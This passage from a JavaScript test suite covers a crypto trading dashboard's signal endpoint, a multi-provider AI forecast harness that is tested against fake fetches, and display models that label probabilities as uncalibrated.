      expect(s.probabilities.calibrated).toBe(false);
      expect(s.probabilities.method).toBe("uncalibrated-identity");
      expect(s.expectedNetReturn.validated).toBe(false);
      expect(s.unavailable.map((u) => u.id).includes("whaleOnChain")).toBe(true);
      expect(s.unavailable.map((u) => u.id).includes("sentimentNews")).toBe(true);
      expect(s.unavailable.map((u) => u.id).includes("macroCrossMarket")).toBe(true);
      expect(s.adaptation.dormant).toBe(true);
      expect(s.disclaimer.includes("Advisory only")).toBe(true);
      // Agent vote accepted as a query param and recorded in the output.
      const rv = await fetch(base + "/api/market/ssie/BTC?vote=LONG&conviction=0.9");
      expect(rv.status).toBe(200);
      const voted = await rv.json();
      expect(voted.ssie.inputs.agentVoteSupplied).toBe(true);
      expect(voted.ssie.inputs.agentVote).toEqual({ direction: "LONG", conviction: 0.9 });
      // Bad vote -> 400, never a 503 or an assessment.
      const rb = await fetch(base + "/api/market/ssie/BTC?vote=UP&conviction=0.5");
      expect(rb.status).toBe(400);
      const rb2 = await fetch(base + "/api/market/ssie/BTC?vote=LONG&conviction=2");
      expect(rb2.status).toBe(400);
    } finally {
      app.setRegimeService(origRegime);
      app.setDataFeedService(origFeed);
      app.setSuperSignalService(origSsie);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  it("GET /api/market/ssie/:symbol 503s on stale feed, unsourceable candles and a non-fresh matrix — never a guessed assessment", async () => {
    const app = require("./server.js");
    const origRegime = app.regimeService;
    const origFeed = app.dataFeedService;
    const origMatrix = app.forceMatrix;
    const origSsie = app.ssieService;
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      const fakeRegime = { getCandles: async () => ({ candles: mcCandles(), source: "fake", degraded: false }) };
      const fakeFeed = {
        requireFresh: () => ({ ok: true, detail: "spot fresh" }),
        getSnapshot: async () => fullSnapshot(),
      };
      app.setRegimeService(fakeRegime);
      app.setDataFeedService(fakeFeed);
      app.setSuperSignalService(new SuperSignalService());
      // Stale feed -> 503.
      app.setDataFeedService({ requireFresh: () => ({ ok: false, detail: "spot stale" }) });
      let r = await fetch(base + "/api/market/ssie/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("SSIE_UNAVAILABLE");
      // Unsourceable candles -> 503.
      app.setDataFeedService(fakeFeed);
      app.setRegimeService({ getCandles: async () => { throw new Error("coingecko down"); } });
      r = await fetch(base + "/api/market/ssie/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("SSIE_UNAVAILABLE");
      // Non-fresh matrix -> 503.
      app.setRegimeService(fakeRegime);
      app.setForceMatrix({ evaluate: () => ({ status: "unavailable", detectors: [] }) });
      r = await fetch(base + "/api/market/ssie/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("SSIE_UNAVAILABLE");
    } finally {
      app.setRegimeService(origRegime);
      app.setDataFeedService(origFeed);
      app.setForceMatrix(origMatrix);
      app.setSuperSignalService(origSsie);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  it("a failed Monte Carlo degrades the simulation category to unavailable instead of 503ing the SSIE", async () => {
    const app = require("./server.js");
    const origRegime = app.regimeService;
    const origFeed = app.dataFeedService;
    const origMc = app.monteCarloService;
    const origSsie = app.ssieService;
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      app.setRegimeService({ getCandles: async () => ({ candles: mcCandles(), source: "fake", degraded: false }) });
      app.setDataFeedService({
        requireFresh: () => ({ ok: true, detail: "spot fresh" }),
        getSnapshot: async () => fullSnapshot(),
      });
      app.setMonteCarloService({ simulateFromCandles: () => { throw new Error("sim failed"); } });
      app.setSuperSignalService(new SuperSignalService());
      const r = await fetch(base + "/api/market/ssie/BTC");
      expect(r.status).toBe(200);
      const body = await r.json();
      expect(body.success).toBe(true);
      const simCat = body.ssie.categories.find((c) => c.id === "simulationForecasts");
      expect(simCat.available).toBe(false);
      expect(body.ssie.unavailable.map((u) => u.id).includes("simulationForecasts")).toBe(true);
      expect(body.ssie.inputs.simulationSupplied).toBe(false);
    } finally {
      app.setRegimeService(origRegime);
      app.setDataFeedService(origFeed);
      app.setMonteCarloService(origMc);
      app.setSuperSignalService(origSsie);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  // ── UI hooks ─────────────────────────────────────────────────────────

  it("index.html shows the Super Signal panel with the uncalibrated + heuristic labels, fetched when the panel opens", () => {
    const html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
    expect(html).toContain("/api/market/ssie/");
    expect(html).toContain("renderSuperSignal");
    expect(html).toContain("Super Signal");
    expect(html).toContain("UNCALIBRATED");
    expect(html).toContain("NOT validated");
    expect(html).toContain("Advisory only");
    expect(html).toContain("renderForceMatrix(); renderMonteCarlo(); renderSuperSignal(); renderEvolution();");
    const server = fs.readFileSync(path.join(__dirname, "server.js"), "utf8");
    expect(server).toContain("setSuperSignalService");
    expect(server).toContain("SSIE_UNAVAILABLE");
    expect(server).toContain("/api/market/ssie/:symbol");
  });
});

/**
 * PHASE 5 — MULTI-AI ARENA TEST SNIPPET (for the coordinator to merge into tests.js)
 * -----------------------------------------------------------------------------------
 * Merge instructions: paste this whole describe block into tests.js (after the
 * Phase 3 describe is a natural home). It uses only the harness's own
 * describe/it/expect — `expect` has NO `.not`. No test here touches the live
 * network: every provider call goes through an injected fake fetch, and the
 * Groq key used is a dummy string. Nothing in this snippet calls a trade
 * endpoint or touches the running server.
 *
 * Covers:
 *   1. Common forecast interface shape for every provider.
 *   2. Unconfigured provider returns `not_configured` and NO forecast (never faked).
 *   3. Snapshot builder produces a timestamped snapshot with a stable hash
 *      (same inputs -> same hash; different price -> different hash).
 *   4. Harness scoring is correct on synthetic resolved forecasts (hit rate + Brier).
 *   5. Groq provider works against a fake fetch (no live API in tests).
 *   6. There is deliberately NO ensemble/combine function.
 */
describe("Phase 5 — Multi-AI Arena (providers, snapshot, measurement harness)", () => {
  const AIClient = require("./services/AIProviderClient.js");
  const { buildMarketSnapshot } = require("./services/MarketSnapshot.js");
  const { MarketForceMatrix } = require("./services/MarketForceMatrix.js");
  const { MonteCarloService } = require("./services/MonteCarloService.js");

  const FAKE_FORECAST_JSON = '{"direction":"LONG","confidence":0.65,' +
    '"reasoning":"test reasoning","uncertainty":"test uncertainty","contradictions":"test contradictions"}';

  // Fake fetch per provider API style. Records the URL so tests can prove
  // each provider was called at its own endpoint (and Groq at the proxy URL).
  function fakeFetchFactory(calls) {
    return async (url, opts) => {
      calls.push({ url: String(url), body: opts && opts.body ? JSON.parse(opts.body) : null });
      if (String(url).includes("api.groq.com")) {
        return { ok: true, status: 200, json: async () => ({ choices: [{ message: { content: FAKE_FORECAST_JSON } }] }) };
      }
      if (String(url).includes("api.openai.com") || String(url).includes("api.x.ai")) {
        return { ok: true, status: 200, json: async () => ({ choices: [{ message: { content: FAKE_FORECAST_JSON } }] }) };
      }
      if (String(url).includes("api.anthropic.com")) {
        return { ok: true, status: 200, json: async () => ({ content: [{ type: "text", text: FAKE_FORECAST_JSON }] }) };
      }
      return { ok: false, status: 404, json: async () => ({ error: { message: "not found" } }) };
    };
  }

  // Synthetic candles: 720 hourly bars rising steadily (BULL regime).
  function syntheticCandles() {
    const close = [], high = [], low = [], open = [], timestamp = [];
    for (let i = 0; i < 720; i++) {
      const c = 60000 + i * 8;
      close.push(c); high.push(c * 1.002); low.push(c * 0.998); open.push(c);
      timestamp.push(1700000000000 + i * 3600000);
    }
    return { open, high, low, close, timestamp, source: "synthetic" };
  }

  async function syntheticSnapshot() {
    return buildMarketSnapshot({
      symbol: "BTC",
      candles: syntheticCandles(),
      forceMatrix: new MarketForceMatrix(),
      monteCarloService: new MonteCarloService(),
      now: 1700000000000 + 719 * 3600000,
    });
  }

  // Save/restore env around tests that mutate keys, so no other suite sees it.
  function withEnv(vars, fn) {
    const saved = {};
    for (const k of Object.keys(vars)) { saved[k] = process.env[k]; }
    for (const k of Object.keys(vars)) {
      if (vars[k] === undefined) delete process.env[k];
      else process.env[k] = vars[k];
    }
    let out;
    try { out = fn(); } catch (e) { restoreEnv(saved); throw e; }
    if (out && typeof out.then === "function") {
      return out.then(
        (v) => { restoreEnv(saved); return v; },
        (e) => { restoreEnv(saved); throw e; }
      );
    }
    restoreEnv(saved);
    return out;
  }
  function restoreEnv(saved) {
    for (const k of Object.keys(saved)) {
      if (saved[k] === undefined) delete process.env[k];
      else process.env[k] = saved[k];
    }
  }

  // ── 1. Common forecast interface shape, every provider ────────────────

  it("every provider returns the common forecast shape via a fake fetch", async () => {
    await withEnv({ GROQ_API_KEY: "test-key", OPENAI_API_KEY: "test-key", ANTHROPIC_API_KEY: "test-key", XAI_API_KEY: "test-key" }, async () => {
      const snapshot = await syntheticSnapshot();
      const calls = [];
      for (const name of ["groq", "openai", "anthropic", "xai"]) {
        const result = await AIClient.forecast({ provider: name, snapshot, fetchImpl: fakeFetchFactory(calls) });
        expect(result.status).toBe("ok");
        expect(result.provider).toBe(name);
        expect(typeof result.model).toBe("string");
        expect(result.direction).toBe("LONG");
        expect(result.confidence).toBe(0.65);
        expect(result.reasoning).toBe("test reasoning");
        expect(result.uncertainty).toBe("test uncertainty");
        expect(result.contradictions).toBe("test contradictions");
        expect(typeof result.timestamp).toBe("string");
        expect(result.snapshotHash).toBe(snapshot.snapshotHash);
        expect(result.snapshotTimestamp).toBe(snapshot.timestamp);
        expect(result.horizonHours).toBe(4);
      }
    });
  });

  it("each provider calls its own endpoint (Groq via the proxy translation URL)", async () => {
    await withEnv({ GROQ_API_KEY: "k", OPENAI_API_KEY: "k", ANTHROPIC_API_KEY: "k", XAI_API_KEY: "k" }, async () => {
      const snapshot = await syntheticSnapshot();
      const calls = [];
      const fake = fakeFetchFactory(calls);
      await AIClient.forecast({ provider: "groq", snapshot, fetchImpl: fake });
      await AIClient.forecast({ provider: "openai", snapshot, fetchImpl: fake });
      await AIClient.forecast({ provider: "anthropic", snapshot, fetchImpl: fake });
      await AIClient.forecast({ provider: "xai", snapshot, fetchImpl: fake });
      expect(calls.length).toBe(4);
      expect(calls[0].url).toBe("https://api.groq.com/openai/v1/chat/completions");
      expect(calls[0].body.model).toBe("openai/gpt-oss-120b");
      expect(calls[1].url).toBe("https://api.openai.com/v1/chat/completions");
      expect(calls[2].url).toBe("https://api.anthropic.com/v1/messages");
      expect(calls[3].url).toBe("https://api.x.ai/v1/chat/completions");
    });
  });

  it("listProviders reports status per provider without calling anything", () => {
    const statuses = AIClient.listProviders();
    expect(statuses.length).toBe(4);
    const names = statuses.map((s) => s.provider);
    expect(names).toEqual(["groq", "openai", "anthropic", "xai"]);
    for (const s of statuses) {
      expect(typeof s.model).toBe("string");
      expect(typeof s.envVar).toBe("string");
      expect(s.status === "configured" || s.status === "not_configured").toBe(true);
    }
  });

  // ── 2. Unconfigured provider: not_configured, never a fake forecast ────

  it("unconfigured provider returns not_configured and no forecast", async () => {
    await withEnv({ OPENAI_API_KEY: undefined, ANTHROPIC_API_KEY: undefined, XAI_API_KEY: undefined }, async () => {
      const snapshot = await syntheticSnapshot();
      const calls = [];
      for (const name of ["openai", "anthropic", "xai"]) {
        const result = await AIClient.forecast({ provider: name, snapshot, fetchImpl: fakeFetchFactory(calls) });
        expect(result.status).toBe("not_configured");
        expect(result.forecast).toBe(null);
        expect(result.direction).toBe(undefined);
        expect(result.confidence).toBe(undefined);
        expect(result.error).toContain("not set");
      }
      expect(calls.length).toBe(0); // no HTTP call was even attempted
    });
  });

  it("unknown provider is rejected, not silently mapped to Groq", async () => {
    const snapshot = await syntheticSnapshot();
    const result = await AIClient.forecast({ provider: "deepseek", snapshot, fetchImpl: fakeFetchFactory([]) });
    expect(result.status).toBe("unknown_provider");
    expect(result.forecast).toBe(null);
  });

  it("a forecast without a snapshot hash is refused (forecasts must be comparable)", async () => {
    await withEnv({ GROQ_API_KEY: "k" }, async () => {
      const result = await AIClient.forecast({ provider: "groq", snapshot: { symbol: "BTC" }, fetchImpl: fakeFetchFactory([]) });
      expect(result.status).toBe("invalid_snapshot");
      expect(result.forecast).toBe(null);
    });
  });

  // ── 3. Snapshot builder: timestamped, stable hash ──────────────────────

  it("snapshot is timestamped and carries spot, regime, matrix and Monte Carlo", async () => {
    const snapshot = await syntheticSnapshot();
    expect(snapshot.symbol).toBe("BTC");
    expect(snapshot.timestamp).toBe("2023-12-14T21:13:20.000Z");
    expect(typeof snapshot.snapshotHash).toBe("string");
    expect(snapshot.snapshotHash.length).toBe(64);
    expect(snapshot.spot.price).toBe(65752);
    expect(snapshot.spot.status).toBe("cached-candles");
    expect(snapshot.regime.label).toBe("BULL");
    expect(typeof snapshot.regime.confidence).toBe("number");
    expect(snapshot.matrix.status).toBe("fresh");
    expect(snapshot.matrix.counts.total).toBe(28);
    expect(snapshot.monteCarlo).toBeTruthy();
    expect(typeof snapshot.monteCarlo.upsideProb).toBe("number");
    expect(snapshot.candles.count).toBe(720);
  });

  it("same inputs give the same hash; a different price gives a different hash", async () => {
    const a = await syntheticSnapshot();
    const b = await syntheticSnapshot();
    expect(a.snapshotHash).toBe(b.snapshotHash);
    const shifted = syntheticCandles();
    shifted.close[719] = shifted.close[719] + 1; // one dollar different on the last bar
    const c = await buildMarketSnapshot({
      symbol: "BTC", candles: shifted,
      forceMatrix: new MarketForceMatrix(), monteCarloService: new MonteCarloService(),
      now: 1700000000000 + 719 * 3600000,
    });
    expect(c.snapshotHash === a.snapshotHash).toBe(false);
  });

  it("snapshot without optional services still builds (matrix/MC report unavailable, never invented)", async () => {
    const snapshot = await buildMarketSnapshot({ symbol: "BTC", candles: syntheticCandles(), now: 1700000000000 + 719 * 3600000 });
    expect(snapshot.regime.label).toBe("BULL");
    expect(snapshot.matrix.status).toBe("unavailable");
    expect(snapshot.monteCarlo).toBe(null);
    expect(typeof snapshot.snapshotHash).toBe("string");
  });

  it("snapshot with too few candles reports regime unavailable instead of guessing", async () => {
    const few = syntheticCandles();
    for (const k of ["open", "high", "low", "close", "timestamp"]) few[k] = few[k].slice(0, 10);
    const snapshot = await buildMarketSnapshot({ symbol: "BTC", candles: few, now: 1700000000000 + 9 * 3600000 });
    expect(snapshot.regime.label).toBe(null);
    expect(snapshot.regime.status).toBe("unavailable");
  });

  // ── 4. Harness scoring on synthetic resolved forecasts ─────────────────

  it("resolveForecast: hit, P(up) and Brier are correct for LONG/SHORT/HOLD", () => {
    const longWin = AIClient.resolveForecast({ direction: "LONG", confidence: 0.7 }, 60000, 61200);
    expect(longWin.outcomeUp).toBe(true);
    expect(longWin.hit).toBe(true);
    expect(longWin.pUp).toBe(0.7);
    expect(longWin.brier).toBeCloseTo(0.09, 10);
    expect(longWin.movePct).toBeCloseTo(2, 10);

    const shortWin = AIClient.resolveForecast({ direction: "SHORT", confidence: 0.8 }, 60000, 59400);
    expect(shortWin.outcomeUp).toBe(false);
    expect(shortWin.hit).toBe(true);
    expect(shortWin.pUp).toBeCloseTo(0.2, 10);
    expect(shortWin.brier).toBeCloseTo(0.04, 10);

    const shortLoss = AIClient.resolveForecast({ direction: "SHORT", confidence: 0.8 }, 60000, 60600);
    expect(shortLoss.hit).toBe(false);
    expect(shortLoss.brier).toBeCloseTo(0.64, 10); // confident and wrong is punished

    const hold = AIClient.resolveForecast({ direction: "HOLD", confidence: 0.5 }, 60000, 60600);
    expect(hold.hit).toBe(null); // HOLD makes no directional claim
    expect(hold.pUp).toBe(0.5);
    expect(hold.brier).toBe(0.25);
  });

  it("scoreForecasts: hit rate counts directional calls only, Brier is the mean", () => {
    const rows = [
      AIClient.resolveForecast({ direction: "LONG", confidence: 0.7 }, 60000, 61200),  // hit, brier .09
      AIClient.resolveForecast({ direction: "SHORT", confidence: 0.8 }, 60000, 59400), // hit, brier .04
      AIClient.resolveForecast({ direction: "SHORT", confidence: 0.8 }, 60000, 60600), // miss, brier .64
      AIClient.resolveForecast({ direction: "HOLD", confidence: 0.5 }, 60000, 60600),  // no claim, brier .25
    ];
    const score = AIClient.scoreForecasts(rows);
    expect(score.n).toBe(4);
    expect(score.nDirectional).toBe(3);
    expect(score.nHold).toBe(1);
    expect(score.hits).toBe(2);
    expect(score.hitRate).toBeCloseTo(2 / 3, 10);
    expect(score.brier).toBeCloseTo((0.09 + 0.04 + 0.64 + 0.25) / 4, 10);
    expect(score.meanConfidenceDirectional).toBeCloseTo((0.7 + 0.8 + 0.8) / 3, 10);
    // Mean directional confidence 0.7667 vs hit rate 0.6667 -> overconfident by 0.1.
    expect(score.calibrationGap).toBeCloseTo(0.1, 10);
  });

  it("scoreForecasts with no directional calls has a null hit rate, not a fake 0 or 1", () => {
    const score = AIClient.scoreForecasts([
      AIClient.resolveForecast({ direction: "HOLD", confidence: 0.5 }, 60000, 60600),
    ]);
    expect(score.n).toBe(1);
    expect(score.nDirectional).toBe(0);
    expect(score.hitRate).toBe(null);
    expect(score.calibrationGap).toBe(null);
  });

  it("parseForecastText rejects a non-JSON answer and a bad direction (invalid_response, never guessed)", () => {
    expect(AIClient.parseForecastText("no json here at all").ok).toBe(false);
    expect(AIClient.parseForecastText('{"direction":"MOON","confidence":0.9}').ok).toBe(false);
    expect(AIClient.parseForecastText('{"direction":"LONG"}').ok).toBe(false);
    const ok = AIClient.parseForecastText('Some prose {"direction":"short","confidence":0.6,"reasoning":"r"} trailing');
    expect(ok.ok).toBe(true);
    expect(ok.forecast.direction).toBe("SHORT");
    expect(ok.forecast.confidence).toBe(0.6);
  });

  // ── 5. Groq provider against a fake fetch ──────────────────────────────

  it("Groq provider works against a fake fetch and records the snapshot hash", async () => {
    await withEnv({ GROQ_API_KEY: "test-key" }, async () => {
      const snapshot = await syntheticSnapshot();
      const calls = [];
      const result = await AIClient.forecast({ provider: "groq", snapshot, fetchImpl: fakeFetchFactory(calls) });
      expect(result.status).toBe("ok");
      expect(result.model).toBe("openai/gpt-oss-120b");
      expect(result.direction).toBe("LONG");
      expect(result.snapshotHash).toBe(snapshot.snapshotHash);
      expect(calls.length).toBe(1);
      // The prompt sent is the snapshot serialisation, not a free-form ask.
      expect(calls[0].body.messages[0].content).toContain(snapshot.snapshotHash.slice(0, 16));
    });
  });

  it("Groq provider surfaces a provider error instead of a forecast", async () => {
    await withEnv({ GROQ_API_KEY: "test-key" }, async () => {
      const snapshot = await syntheticSnapshot();
      const failingFetch = async () => ({ ok: false, status: 429, json: async () => ({ error: { message: "rate limited" } }) });
      const result = await AIClient.forecast({ provider: "groq", snapshot, fetchImpl: failingFetch });
      expect(result.status).toBe("provider_error");
      expect(result.forecast).toBe(null);
      expect(result.error).toContain("429");
    });
  });

  // ── 6. No ensemble by design ───────────────────────────────────────────

  it("there is no ensemble/combine function on the client (measurement only)", () => {
    expect(AIClient.combineForecasts).toBe(undefined);
    expect(AIClient.ensemble).toBe(undefined);
    expect(AIClient.combine).toBe(undefined);
    expect(AIClient.vote).toBe(undefined);
    expect(typeof AIClient.forecast).toBe("function");
    expect(typeof AIClient.forecastAll).toBe("function");
    expect(typeof AIClient.resolveForecast).toBe("function");
    expect(typeof AIClient.scoreForecasts).toBe("function");
  });
});


// ══ Phase 9 — Slot Machine Integration (merged 2026-12-06) ═══════════
// Worker A: bot-card probability display + market energy indicators.
// Worker B: multi-model voting display, battle animation, market scan.
// Worker C: evolution events feed, signal discovery, game achievements.
// Honesty rules: displays only; nothing overrides a decision.
// ── Phase 9A test snippet (merge into tests.js) ─────────────────────────
// Standalone describe block for the Phase 9A bot-card probability display
// and market energy indicators (services/SignalCardModel.js). Written to
// be pasted into tests.js as-is: it uses the suite's own describe/it/expect
// (expect has NO .not) and requires its module inside the block, like the
// Phase 3, Phase 5 and Phase 6 blocks. Do NOT edit tests.js to add these —
// the coordinator merges this file. No test touches the real wallet/mm CLI.

describe("Phase 9A — Bot-card probability display & market energy indicators", () => {
  const { buildSsieCardModel, ssieUnavailableModel, buildEnergyModel } =
    require("./services/SignalCardModel.js");

  // A realistic SSIE payload shape (GET /api/market/ssie/:symbol -> ssie),
  // with the honesty flags as the server emits them cold: probabilities
  // uncalibrated, expected return not validated.
  function ssieFixture(overrides) {
    const base = {
      kind: "super-signal",
      symbol: "BTC",
      at: 1700000000000,
      regime: "CHOP",
      regimeConfidence: 0.62,
      assessment: "HOLD",
      assessmentReason: "neither side reaches its threshold",
      scores: { bullish: 0.42, bearish: 0.31, neutral: 0.27 },
      probabilities: {
        long: 0.42, short: 0.31, hold: 0.27,
        calibrated: false, method: "uncalibrated-identity",
      },
      expectedNetReturn: {
        value: 0.012, validated: false, method: "score-heuristic",
      },
      unavailable: [
        { id: "whaleOnChain", name: "Whale and on-chain", startingWeight: 0.1 },
        { id: "sentimentNews", name: "Sentiment and news", startingWeight: 0.1 },
        { id: "macroCrossMarket", name: "Macro and cross-market", startingWeight: 0.1 },
      ],
    };
    return Object.assign(base, overrides || {});
  }

  // A realistic matrix payload shape (GET /api/market/matrix/:symbol ->
  // matrix), fresh from candles with a snapshot whose live feeds are stale.
  function matrixFixture(overrides) {
    const det = (id, category, direction) => ({
      id, name: id, asset: "BTC", category, direction, magnitude: 1,
      confidence: 0.7, timestamp: 1700000000000,
      provenance: "trade-arena:matrix:" + id, horizon: "24h", reliability: 1,
    });
    const base = {
      symbol: "BTC",
      at: 1700000000000,
      status: "fresh",
      regime: "CHOP",
      regimeConfidence: 0.62,
      inputs: {
        candles: { count: 60, degraded: false, source: "coingecko" },
        feeds: {
          spot: "stale", funding: "unavailable", openInterest: "unavailable",
          orderbook: "unavailable", liquidations: "unavailable",
        },
      },
      detectors: [
        det("rsi_bullish", "Momentum", "LONG"),
        det("macd_bullish", "Momentum", "LONG"),
        det("ma_trend_up", "Momentum", "LONG"),
        det("rsi_overbought", "Momentum", "SHORT"),
        det("bollinger_squeeze", "Volatility", "NEUTRAL"),
      ],
      registry: [],
      counts: { total: 28, firing: 5, byCategory: { Momentum: 4, Volatility: 1 } },
    };
    return Object.assign(base, overrides || {});
  }

  // ── 1. SSIE display data mapping ─────────────────────────────────────

  it("uncalibrated flag survives to the rendered model", () => {
    const model = buildSsieCardModel(ssieFixture());
    expect(model.state).toBe("ok");
    expect(model.assessment).toBe("HOLD");
    expect(model.regime).toBe("CHOP");
    expect(model.regimeConfidence).toBe(0.62);
    expect(model.probabilities.calibrated).toBe(false);
    expect(model.probabilities.label).toBe("UNCALIBRATED");
    expect(model.probabilities.text.includes("UNCALIBRATED")).toBe(true);
    expect(model.display.includes("HOLD")).toBe(true);
    expect(model.display.includes("CHOP")).toBe(true);
  });

  it("a calibrated payload is labelled calibrated, not uncalibrated", () => {
    const model = buildSsieCardModel(ssieFixture({
      probabilities: { long: 0.5, short: 0.2, hold: 0.3, calibrated: true, method: "logistic" },
    }));
    expect(model.probabilities.calibrated).toBe(true);
    expect(model.probabilities.label).toBe("calibrated");
    expect(model.probabilities.text.includes("UNCALIBRATED")).toBe(false);
  });

  it("unavailable endpoint produces the unavailable state, never a fabricated assessment", () => {
    [null, undefined, {}, { scores: null }, { assessment: "LONG" }].forEach((bad) => {
      const model = buildSsieCardModel(bad);
      expect(model.state).toBe("unavailable");
      expect(model.assessment).toBe(undefined);
      // No assessment word may leak into the unavailable display text.
      ["LONG", "SHORT", "HOLD", "NO-TRADE"].forEach((word) => {
        expect(model.display.includes(word)).toBe(false);
      });
    });
    const stale = ssieUnavailableModel("stale");
    expect(stale.state).toBe("unavailable");
    expect(stale.display).toBe("Super Signal unavailable — feeds stale");
    expect(stale.display.includes("LONG")).toBe(false);
    const http = ssieUnavailableModel("http", 503);
    expect(http.display.includes("503")).toBe(true);
    expect(http.display.includes("LONG")).toBe(false);
    const net = ssieUnavailableModel("network");
    expect(net.display.includes("fetch failed")).toBe(true);
  });

  // ── 2. Composite score is never rendered as a probability ────────────

  it("scores are labelled scores and probabilities are labelled uncalibrated", () => {
    const model = buildSsieCardModel(ssieFixture());
    // The scores line must say "scores" and must never present a score
    // as a probability — it says "(scores, not probabilities)".
    expect(model.scores.text.includes("scores")).toBe(true);
    expect(model.scores.text.includes("probability")).toBe(false);
    // The probabilities line must carry the uncalibrated label, and the
    // scores and probabilities must be separate fields, not one number
    // doing both jobs.
    expect(model.probabilities.text.includes("UNCALIBRATED")).toBe(true);
    expect(model.scores.text === model.probabilities.text).toBe(false);
    // The card display line is built from the scores, labelled as scores.
    expect(model.display.includes("scores, not probabilities")).toBe(true);
    expect(model.display.includes("probability")).toBe(false);
    // The hover microcopy names the distinction explicitly.
    expect(model.title.includes("not probabilities")).toBe(true);
    expect(model.title.includes("UNCALIBRATED")).toBe(true);
  });

  it("expected return is labelled NOT validated, and omitted when null", () => {
    const withValue = buildSsieCardModel(ssieFixture());
    expect(withValue.expectedReturn).toBeDefined();
    expect(withValue.expectedReturn.text.includes("NOT validated")).toBe(true);
    expect(withValue.title.includes("NOT validated")).toBe(true);
    // Null value means "not computable", not zero: the field is omitted.
    const noSim = buildSsieCardModel(ssieFixture({
      expectedNetReturn: { value: null, validated: false, method: "score-heuristic" },
    }));
    expect(noSim.expectedReturn).toBe(null);
    expect(noSim.title.includes("not computable")).toBe(true);
    expect(noSim.title.includes("0.00%")).toBe(false);
  });

  // ── 3. Energy indicators ─────────────────────────────────────────────

  it("counts firing detectors by direction from a fixture matrix response", () => {
    const model = buildEnergyModel(matrixFixture());
    expect(model.state).toBe("ok");
    expect(model.regime).toBe("CHOP");
    expect(model.regimeConfidence).toBe(0.62);
    expect(model.longCount).toBe(3);
    expect(model.shortCount).toBe(1);
    expect(model.neutralCount).toBe(1);
    expect(model.totalFiring).toBe(5);
    expect(model.display.includes("3 LONG / 1 SHORT / 1 neutral")).toBe(true);
    // The hover microcopy names its source inputs.
    expect(model.title.includes("3 detectors firing LONG")).toBe(true);
    expect(model.title.includes("regime CHOP")).toBe(true);
  });

  it("volatility state comes from the firing volatility detectors only", () => {
    const squeeze = buildEnergyModel(matrixFixture());
    expect(squeeze.volState).toBe("Bollinger squeeze");
    const expanding = buildEnergyModel(matrixFixture({
      detectors: [
        { id: "atr_expansion", name: "ATR Expansion", asset: "BTC", category: "Volatility", direction: "NEUTRAL", magnitude: 2.4, confidence: 0.7, timestamp: 1700000000000, provenance: "trade-arena:matrix:atr_expansion", horizon: "24h", reliability: 1 },
        { id: "rsi_bullish", name: "RSI Bullish", asset: "BTC", category: "Momentum", direction: "LONG", magnitude: 1, confidence: 0.7, timestamp: 1700000000000, provenance: "trade-arena:matrix:rsi_bullish", horizon: "24h", reliability: 1 },
      ],
      counts: { total: 28, firing: 2, byCategory: { Volatility: 1, Momentum: 1 } },
    }));
    expect(expanding.volState).toBe("ATR expanding");
    // No volatility detector firing: the state says so, it is not guessed.
    const quiet = buildEnergyModel(matrixFixture({
      detectors: [
        { id: "rsi_bullish", name: "RSI Bullish", asset: "BTC", category: "Momentum", direction: "LONG", magnitude: 1, confidence: 0.7, timestamp: 1700000000000, provenance: "trade-arena:matrix:rsi_bullish", horizon: "24h", reliability: 1 },
      ],
      counts: { total: 28, firing: 1, byCategory: { Momentum: 1 } },
    }));
    expect(quiet.volState).toBe("no volatility signal");
    expect(quiet.display.includes("no volatility signal")).toBe(true);
  });

  it("missing snapshot degrades to candle-only indicators, never invented feed data", () => {
    // No snapshot at all: inputs.feeds absent.
    const noSnapshot = buildEnergyModel(matrixFixture({ inputs: { candles: { count: 60, degraded: false, source: "coingecko" }, feeds: null } }));
    expect(noSnapshot.state).toBe("ok");
    expect(noSnapshot.longCount).toBe(3);
    expect(noSnapshot.feedNote.includes("candle-only")).toBe(true);
    expect(noSnapshot.title.includes("orderbook")).toBe(false);
    expect(noSnapshot.title.includes("funding")).toBe(false);
    // Snapshot present but every live feed stale/unavailable: still
    // candle-only, counts still from the real detectors.
    const staleFeeds = buildEnergyModel(matrixFixture());
    expect(staleFeeds.feedNote.includes("candle-only")).toBe(true);
    expect(staleFeeds.feedNote.includes("no live feed fresh")).toBe(true);
    // A fresh orderbook feed is named when it really is fresh.
    const withBook = buildEnergyModel(matrixFixture({
      inputs: {
        candles: { count: 60, degraded: false, source: "coingecko" },
        feeds: { spot: "fresh", funding: "unavailable", openInterest: "unavailable", orderbook: "fresh", liquidations: "unavailable" },
      },
    }));
    expect(withBook.feedNote.includes("orderbook")).toBe(true);
    expect(withBook.feedNote.includes("candle-only")).toBe(false);
  });

  it("a missing or stale matrix degrades to unavailable, never invented indicators", () => {
    [null, undefined, {}, { status: "unavailable", detectors: [] }].forEach((bad) => {
      const model = buildEnergyModel(bad);
      expect(model.state).toBe("unavailable");
      expect(model.longCount).toBe(undefined);
      expect(model.display.includes("unavailable")).toBe(true);
    });
    // A stale matrix with detectors attached must NOT be read: the
    // detectors are not fresh, so no counts are produced.
    const stale = buildEnergyModel(matrixFixture({ status: "unavailable" }));
    expect(stale.state).toBe("unavailable");
    expect(stale.longCount).toBe(undefined);
  });
});

// Phase 9 Worker B — Multi-model voting display / AI battle / market scan
// (SNIPPET — merge into tests.js).
//
// Tests the pure module services/Phase9VoteDisplay.js plus the index.html
// wiring (spinBot starts the scan only when a real decision computation
// begins and lands it on the real decision; callAI reveals votes in
// order; the breakdown element exists and is not hidden in fleet view).
// No test touches the real wallet or the mm CLI. No random source is
// used anywhere in this work.

describe("Phase 9 Worker B — Voting display, battle animation, market scan", () => {
  const P9 = require("./services/Phase9VoteDisplay.js");
  const fs = require("fs");

  const FIXTURE_DECISION = {
    token: "BTC",
    method: "SPOT LONG",
    reasoning: "3/4 voting agents agree",
    ensemble: {
      mom:  { vote: "LONG",  conviction: 0.72, reasoning: "strong 24h move" },
      vol:  { vote: "LONG",  conviction: 0.7,  reasoning: "Trending" },
      pol:  { vote: "SHORT", conviction: 0.61, reasoning: "one-sided filings" },
